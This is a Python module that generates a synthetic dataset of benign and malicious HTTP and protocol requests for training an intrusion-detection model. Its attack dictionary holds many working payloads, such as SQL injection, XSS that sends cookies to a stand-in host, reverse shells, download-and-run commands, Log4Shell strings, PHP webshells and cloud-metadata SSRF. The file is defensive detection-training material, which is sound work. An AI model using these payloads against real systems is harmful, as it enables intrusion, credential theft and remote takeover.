"""Synthetic seed dataset for the inline model (also used by ``port-authority train --with-seed``).

The malicious samples are standard, publicly documented WAF test strings (the same kinds
found in OWASP CRS regression tests), placed into realistic HTTP and protocol contexts with
random encodings. Benign samples deliberately include look-alikes ("union station",
"/scripts/app.js", "O'Reilly") so the model learns structure rather than keywords.

Attack *families* are split between train and test, so the test metrics measure how well
the model generalizes to payloads it has never seen.
"""
from __future__ import annotations

import json
import random
from urllib.parse import quote

ATTACKS = {
    "sqli": [
        "' OR 1=1--", "' OR '1'='1", "1 UNION SELECT username,password FROM users--",
        "1' AND SLEEP(5)--", "1; DROP TABLE users--", "admin'--",
        "' UNION ALL SELECT NULL,NULL,table_name FROM information_schema.tables--",
        "1' AND extractvalue(1,concat(0x7e,version()))--", "1 AND 1=CONVERT(int,@@version)",
        "')) OR (('x'='x", "1' ORDER BY 10--", "'; EXEC xp_cmdshell('dir')--",
        "1' AND (SELECT COUNT(*) FROM users)>0--", "1 or pg_sleep(10)--", "' WAITFOR DELAY '0:0:5'--",
        "1' UNION/**/SELECT/**/1,2,group_concat(column_name)/**/FROM/**/information_schema.columns#",
        "-1 UNION SELECT 1,load_file('/etc/passwd'),3", "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--",
        "' || (SELECT CASE WHEN (1=1) THEN pg_sleep(3) ELSE pg_sleep(0) END)--", "1 AND updatexml(1,concat(0x3a,user()),1)",
    ],
    "xss": [
        "<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>", "<svg/onload=alert(1)>",
        "\"><script>fetch('//evil.example/'+document.cookie)</script>", "javascript:alert(1)",
        "<iframe src=javascript:alert(1)>", "<body onload=alert(1)>", "'-alert(1)-'",
        "<details open ontoggle=alert(1)>", "<ScRiPt>eval(atob('YWxlcnQoMSk='))</sCrIpT>",
        "<a href=\"javascript:confirm(1)\">x</a>", "<math><mtext><table><mglyph><svg><mtext><textarea><path id=\"</textarea><img onerror=alert(1) src=1>\">",
        "<input autofocus onfocus=alert(1)>", "<video><source onerror=\"alert(1)\">", "\"><img src=1 onpointerover=prompt(1)>",
    ],
    "traversal": [
        "../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//....//etc/passwd",
        "..\\..\\..\\windows\\win.ini", "/proc/self/environ", "%2e%2e%2f%2e%2e%2fetc%2fshadow",
        "..%252f..%252f..%252fetc%252fpasswd", "/../../../../../../boot.ini", "file:///etc/passwd",
        "....\\\\....\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts",
    ],
    "cmdi": [
        "; cat /etc/passwd", "| id", "`whoami`", "$(curl http://evil.example/x.sh|sh)",
        "&& wget http://203.0.113.7/bot -O /tmp/b; chmod +x /tmp/b", "; nc -e /bin/sh 203.0.113.9 4444",
        "bash -i >& /dev/tcp/203.0.113.5/443 0>&1", "() { :; }; /bin/bash -c 'id'",
        "|| uname -a", "; python3 -c 'import socket,os,pty;s=socket.socket()'",
        "$(echo cm0gLXJmIC90bXAvKg==|base64 -d|sh)", "& powershell -enc SQBFAFgA", "; busybox wget http://203.0.113.8/m -O-|sh",
    ],
    "jndi": [
        "${jndi:ldap://evil.example/a}", "${${lower:j}ndi:${lower:l}dap://x/a}", "${jndi:rmi://203.0.113.1:1099/x}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://x/y}", "${jndi:dns://evil.example/q}", "${${env:NaN:-j}ndi${env:NaN:-:}ldap://x}",
    ],
    "ssti": [
        "{{7*7}}", "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "${7*7}",
        "{{''.__class__.__mro__[1].__subclasses__()}}", "<%= 7*7 %>", "#{7*7}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://evil.example/x.dtd"> %ext;]><r/>',
    ],
    "php": [
        "php://filter/convert.base64-encode/resource=index.php", "<?php system($_GET['c']); ?>",
        "/index.php?-d allow_url_include=1 -d auto_prepend_file=php://input", "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+",
        "<?php eval(base64_decode($_POST['x'])); ?>", "expect://id",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://metadata.google.internal/computeMetadata/v1/",
        "http://[fd00:ec2::254]/latest/meta-data/", "gopher://127.0.0.1:6379/_FLUSHALL", "http://100.100.100.200/latest/meta-data/",
    ],
    "probe": [
        "/.env", "/.git/config", "/wp-config.php.bak", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "/actuator/env", "/.aws/credentials", "/cgi-bin/luci/;stok=/locale", "/boaform/admin/formLogin", "/HNAP1/",
        "/shell?cd+/tmp;rm+-rf+*;wget+http://203.0.113.3/m.sh", "/_ignition/execute-solution", "/.ssh/id_rsa",
        "/phpinfo.php", "/wls-wsat/CoordinatorPortType", "/.DS_Store", "/server-status", "/console/login/LoginForm.jsp",
    ],
    "java": [
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di",
        "%{(#_memberAccess['allowStaticMethodAccess']=true).(@java.lang.Runtime@getRuntime().exec('id'))}",
        "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg==",
    ],
    "redis": ["CONFIG SET dir /var/spool/cron", "SLAVEOF 203.0.113.4 6379", "MODULE LOAD /tmp/exp.so", "CONFIG SET dbfilename authorized_keys"],
    # Mass-exploitation requests seen on every public server (router, webshell, file-read and SSRF probes). Without
    # them a model trained on realistic benign traffic stopped confirming these rules' matches.
    "mass_exploit": [
        "/boaform/admin/formLogin?username=admin&psd=admin", "/boaform/adminformLogout//boaform/admin/login.asp",
        "/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id>/tmp/x)",
        "/shell?cd+/tmp;rm+-rf+*;wget+http://203.0.113.9/x.sh;sh+x.sh", "/GponForm/diag_Form?images/",
        "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://203.0.113.5/m+-O+/tmp/m",
        "/wp-content/plugins/hellopress/wp_filemanager.php", "/alfa.php", "/wso.php", "/xmrlpc.php?p=", "/c99.php",
        "/ALFA_DATA/alfacgiapi/perl.alfa", "/wp-content/themes/twentytwenty/classwithtostring.php", "/lock360.php",
        "/@fs/etc/passwd?raw??", "/@fs/root/.env?import&raw??", "/@fs/proc/self/environ?raw??",
        "/index.php?page=php://filter/read=convert.base64-encode/resource=config.php",
        "/?url=http://169.254.169.254/latest/meta-data/", "/proxy?target=http://169.254.169.254/latest/user-data",
        "/fetch?u=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "/view.php?file=../../../../../../etc/passwd", "/download?path=..%2f..%2f..%2f..%2fproc%2fself%2fenviron",
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "/actuator/gateway/routes/x", "/SetupWizard.aspx/xyz", "/developmentserver/metadatauploader",
        "/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input",
        "/cgi-bin/webapi?cmd=;wget http://203.0.113.7/a;chmod 777 a;./a",
    ],
}
SCANNER_UAS = ["sqlmap/1.7.2#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.5.0)", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
               "Mozilla/5.0 zgrab/0.x", "masscan/1.3 (https://github.com/robertdavidgraham/masscan)", "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
               "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)", "gobuster/3.6"]
BENIGN_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "curl/8.5.0", "python-requests/2.32.3", "Go-http-client/2.0", "Mozilla/5.0", "Mozilla/5.0 (compatible)",
    "Wget/1.21.4", "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)", "Apache-HttpClient/4.5.14 (Java/17.0.9)", "axios/1.7.7",
    "Mozilla/5.0 (compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)", "Prometheus/2.53.0", "kube-probe/1.31",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "okhttp/4.12.0",
]
WORDS = ("shoes shirts laptop phone kitchen garden books music travel coffee union station select all excel drop shipping "
         "sleep tips script writing table tennis order history admin dashboard report export import user profile settings "
         "o'reilly rock'n'roll children's toys 50% off c++ tutorial a/b testing q&a how-to cats & dogs").split()
PATHS = ["/", "/index.html", "/about", "/contact", "/products", "/blog", "/search", "/login", "/logout", "/cart",
         "/checkout", "/api/v1/users", "/api/v1/orders", "/api/v2/products", "/static/js/app.{h}.js", "/static/css/main.{h}.css",
         "/images/logo.png", "/favicon.ico", "/robots.txt", "/sitemap.xml", "/scripts/main.js", "/docs/getting-started",
         "/blog/{y}/{m}/{slug}", "/account/settings", "/wp-content/uploads/{y}/{m}/photo.jpg", "/feed", "/health", "/graphql",
         "/scripts/{slug}.js", "/js/vendor/jquery.min.js", "/assets/scripts/app.js", "/account/reset-password", "/docs/sql/select-statements",
         "/blog/union-pacific-history", "/admin/login", "/shell-scripting-guide", "/etc-and-more/{slug}", "/environment/settings",
         "/products/sleep-mask", "/cmd/help", "/execute/order/{h}", "/system/status", "/user/{h}/profile", "/static/{h}/bundle.js",
         "/api/v1/sessions", "/wp-login.php", "/wp-admin/admin-ajax.php", "/.well-known/acme-challenge/{h}", "/metrics", "/healthz"]
PARAMS = ["q", "id", "page", "sort", "category", "search", "user", "lang", "ref", "item", "qty", "redirect", "next", "file", "name", "filter"]
BENIGN_PROTOCOL = [
    "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5", "SSH-2.0-PuTTY_Release_0.81", "EHLO mail.example.com", "HELO client.example.org",
    "MAIL FROM:<alice@example.com>", "RCPT TO:<bob@example.net>", "USER anonymous", "PASS guest@example.com", "*1\r\n$4\r\nPING\r\n",
    "GET session:4821", "SET cache:home 1 EX 60", "INFO replication", "a001 LOGIN alice secret", "STARTTLS", "QUIT", "NOOP",
    "CONFIG GET maxmemory", "SELECT 2", "AUTH PLAIN AGFsaWNlAHNlY3JldA==",
]


# Real traffic, as seen live on a public server: raw requests with a browser's or a tool's own header set, often to
# the bare IP, and the well-known files every crawler and scanner fetches. The first model scored ordinary requests
# like these 0.5-0.8 because the synthetic set had only ever shown it two headers.
WELL_KNOWN = ["/", "/", "/", "/robots.txt", "/sitemap.xml", "/favicon.ico", "/.well-known/security.txt", "/ads.txt",
              "/app-ads.txt", "/humans.txt", "/apple-touch-icon.png", "/apple-touch-icon-precomposed.png",
              "/.well-known/acme-challenge/{tok}", "/.well-known/pki-validation/{tok}.txt", "/manifest.json",
              "/site.webmanifest", "/images/favicon.svg?{n}", "/favicon.ico?{n}", "/index.php", "/login", "/login.php",
              "/llms.txt", "/sitemap_index.xml", "/feed/", "/?v=1", "/{slug}", "/assets/js/{slug}.js", "/css/{slug}.css"]
HOSTS = ["{ip}", "{ip}:80", "{ip}:8880", "{ip}:443", "www.example.com", "shop.example.org", "mail.example.net",
         "webmail.example.com", "dev.example.io"]
HEADER_SETS = [
    # (header lines in order; {ua} {host} {ref} are filled in)
    ["Host: {host}", "User-Agent: {ua}", "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,"
     "image/webp,*/*;q=0.8", "Accept-Language: en-US,en;q=0.5", "Accept-Encoding: gzip, deflate, br",
     "Connection: keep-alive", "Upgrade-Insecure-Requests: 1"],
    ["Host: {host}", "Connection: keep-alive", "Cache-Control: max-age=0", "Upgrade-Insecure-Requests: 1",
     "User-Agent: {ua}", "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
     "Accept-Encoding: gzip, deflate", "Accept-Language: en-GB,en;q=0.9"],
    ["Host: {host}", "User-Agent: {ua}", "Accept: */*"],
    ["Host: {host}", "User-Agent: {ua}", "Accept-Encoding: gzip, deflate", "Accept: */*", "Connection: keep-alive"],
    ["Host: {host}", "Accept-Encoding: identity"],
    ["Accept-Encoding: identity", "Host: {host}", "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
     "User-Agent: {ua}"],
    ["Host: {host}", "User-Agent: {ua}", "Connection: close"],
    ["Connection: close", "Host: {host}", "User-Agent: {ua}"],
    ["Host: {host}", "User-Agent: {ua}", "Accept: */*", "Accept-Encoding: gzip", "Connection: close"],
    ["Host: {host}", "User-Agent: {ua}", "Accept: image/avif,image/webp,image/apng,*/*;q=0.8", "Referer: {ref}",
     "Accept-Encoding: gzip, deflate, br", "Accept-Language: en-US,en;q=0.9"],
]
SCAN_UAS = ["Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)",
            "Mozilla/5.0 (compatible; InternetMeasurement/1.0; +https://internet-measurement.com/)",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 13_2_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) "
            "Version/13.0.3 Mobile/15E148 Safari/604.1", "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like "
            "Gecko) Chrome/41.0.2228.0 Safari/537.36", "facebookexternalhit/1.1", "Mozilla/5.0 (compatible; "
            "Infrawatch/1.0)", "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)",
            "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile "
            "Safari/537.36", "Mozilla/5.0 (compatible; GenomeCrawlerd/1.0)", "Expanse, a Palo Alto Networks company"]


def raw_request(rng):
    """A raw HTTP request as the packet sensor sees it: CRLF, capitalized headers, a real header set."""
    tok = "".join(rng.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_") for _ in range(43))
    path = rng.choice(WELL_KNOWN + PATHS[:12]).format(
        tok=tok, n=rng.randint(10 ** 9, 2 * 10 ** 9), h="%08x" % rng.getrandbits(32), y=rng.randint(2015, 2026),
        m="%02d" % rng.randint(1, 12), slug="-".join(rword(rng).replace("'", "") for _ in range(2)))
    ip = ".".join(str(rng.randint(1, 254)) for _ in range(4))
    host = rng.choice(HOSTS).format(ip=ip)
    ua = rng.choice(BENIGN_UAS + SCAN_UAS)
    ref = f"https://{host.split(':')[0]}{fill_path(rng)}"
    method = rng.choice(["GET"] * 8 + ["HEAD", "OPTIONS"])
    lines = [h.format(host=host, ua=ua, ref=ref) for h in rng.choice(HEADER_SETS)]
    if rng.random() < 0.5:
        return f"{method} {path} HTTP/1.1\r\n" + "\r\n".join(lines) + "\r\n\r\n"
    return f"{method} {path} HTTP/1.1\nuser-agent: {ua}" + (f"\nreferer: {ref}" if rng.random() < 0.3 else "")


def rword(rng):
    return rng.choice(WORDS)


def benign_value(rng):
    kind = rng.random()
    if kind < 0.35:
        return " ".join(rword(rng) for _ in range(rng.randint(1, 4)))
    if kind < 0.6:
        return str(rng.randint(1, 99999))
    if kind < 0.75:
        return rng.choice(["asc", "desc", "-created_at", "price", "en-US", "fr", "true", "false", "home", "/dashboard"])
    if kind < 0.85:
        return f"{rword(rng)}-{rword(rng)}-{rng.randint(1, 99)}"
    return f"{rng.choice(['alice', 'bob', 'carol', 'dave'])}@example.com"


def fill_path(rng):
    p = rng.choice(PATHS)
    return p.format(h="%08x" % rng.getrandbits(32), y=rng.randint(2015, 2026), m="%02d" % rng.randint(1, 12),
                    slug="-".join(rword(rng).replace("'", "") for _ in range(3)))


def encode(rng, payload):
    r = rng.random()
    if r < 0.35:
        return payload
    if r < 0.7:
        return quote(payload, safe="")
    if r < 0.8:
        return quote(quote(payload, safe=""), safe="")
    if r < 0.9:
        return "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in payload)
    return payload.replace(" ", "/**/") if " " in payload else quote(payload, safe="/")


def http_request(rng, path, query="", body="", ua=None, method=None):
    """Two shapes: a raw HTTP request (packet sensor) or 'request line + user-agent' (web-log sensor)."""
    method = method or ("POST" if body else "GET")
    ua = ua or rng.choice(BENIGN_UAS)
    request_line = f"{method} {path}{'?' + query if query else ''} HTTP/1.1"
    if not body and rng.random() < 0.4:  # web-log shape (sensors/weblog.py); logs never contain bodies
        line = f"{request_line}\nuser-agent: {ua}"
        if rng.random() < 0.3:
            line += f"\nreferer: https://www.example.com{fill_path(rng)}"
        return line
    if rng.random() < 0.4:  # raw packet shape with a real header set, for attacks and benign requests alike
        host = rng.choice(HOSTS).format(ip=".".join(str(rng.randint(1, 254)) for _ in range(4)))
        hdrs = [h.format(host=host, ua=ua, ref=f"https://{host}/") for h in rng.choice(HEADER_SETS)]
        if body:
            hdrs += ["Content-Type: application/x-www-form-urlencoded", f"Content-Length: {len(body)}"]
        return f"{request_line}\r\n" + "\r\n".join(hdrs) + "\r\n\r\n" + body
    line = f"{request_line}\nhost: www.example.com\nuser-agent: {ua}"
    if body:
        line += f"\ncontent-type: application/x-www-form-urlencoded\n\n{body}"
    return line


def benign_sample(rng):
    r = rng.random()
    if r < 0.3:
        return raw_request(rng)
    r = rng.random()
    if r < 0.12:
        return rng.choice(BENIGN_PROTOCOL)
    path = fill_path(rng)
    params = rng.sample(PARAMS, rng.randint(0, 3))
    query = "&".join(f"{p}={quote(benign_value(rng))}" for p in params)
    if r < 0.25:
        body = json.dumps({"username": rng.choice(["alice", "bob"]), "password": "Tr0ub4dor&3", "remember": True})
        return http_request(rng, "/api/v1/login", body=body)
    if r < 0.33:
        body = "&".join(f"{p}={quote(benign_value(rng))}" for p in rng.sample(PARAMS, 3))
        return http_request(rng, path, body=body)
    return http_request(rng, path, query)


def malicious_sample(rng, family, payload):
    if family in ("probe", "mass_exploit"):
        return http_request(rng, payload.split("?")[0], payload.split("?")[1] if "?" in payload else "",
                            ua=rng.choice(SCANNER_UAS + BENIGN_UAS))
    if family == "redis":
        return payload if rng.random() < 0.5 else f"*3\r\n$6\r\n{payload}\r\n"
    ctx = rng.random()
    enc = encode(rng, payload)
    if ctx < 0.55:
        return http_request(rng, fill_path(rng), f"{rng.choice(PARAMS)}={enc}")
    if ctx < 0.75:
        return http_request(rng, fill_path(rng), body=f"{rng.choice(PARAMS)}={enc}")
    if ctx < 0.88:
        return http_request(rng, fill_path(rng), ua=payload)
    return http_request(rng, f"/{rword(rng).replace(' ', '')}/{enc}")


def build(seed=42, benign_n=9000, per_payload=24):
    rng = random.Random(seed)
    train: list = []
    test: list = []
    for family, payloads in ATTACKS.items():
        shuffled = payloads[:]
        rng.shuffle(shuffled)
        n_test = max(1, len(shuffled) // 5)
        for i, payload in enumerate(shuffled):
            target = test if i < n_test else train
            for _ in range(per_payload):
                target.append({"text": malicious_sample(rng, family, payload), "label": 1, "family": family})
    # Scanner user agents on otherwise-normal requests are left to rule PA-8002: as model training
    # data they teach it that ordinary short requests are suspicious.
    for i in range(benign_n):
        (test if i % 5 == 0 else train).append({"text": benign_sample(rng), "label": 0, "family": "benign"})
    rng.shuffle(train)
    rng.shuffle(test)
    return train, test


def samples(seed: int = 42):
    """(train, test) as lists of (text, label) tuples."""
    train, test = build(seed=seed)
    return [(r["text"], r["label"]) for r in train], [(r["text"], r["label"]) for r in test]
